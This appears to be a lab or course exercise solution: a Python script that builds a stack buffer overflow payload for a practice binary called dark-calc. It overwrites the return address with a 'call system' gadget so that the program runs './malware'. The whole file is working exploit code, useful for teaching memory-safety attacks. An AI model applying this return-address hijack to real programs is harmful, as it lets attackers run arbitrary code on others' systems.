#!/usr/bin/env python3
"""Task 1: build the payload for attack/dark-calc.

input()'s 16-byte buffer is overflowed and the saved return address is
replaced with the address of eval()'s "mov edi, command_buf; call system"
sequence (0x401a6b).  Before returning, input() has already done
strcpy(command_buf, expression), so command_buf contains "./malware" and
system() runs it as a child of dark-calc.

Note: the fixed stack only has 0x30 bytes below the guard page, so the whole
line must stay shorter than 48 bytes.  This chain is only 32 bytes.
"""
import sys
from struct import pack


def p64(value):
    return pack("<Q", value)


CALL_SYSTEM = 0x401A6B  # eval(): mov edi, command_buf; call system@plt

payload = b"./malware\x00"
payload += b"A" * (24 - len(payload))
payload += p64(CALL_SYSTEM)
payload += b"\n"

sys.stdout.buffer.write(payload)
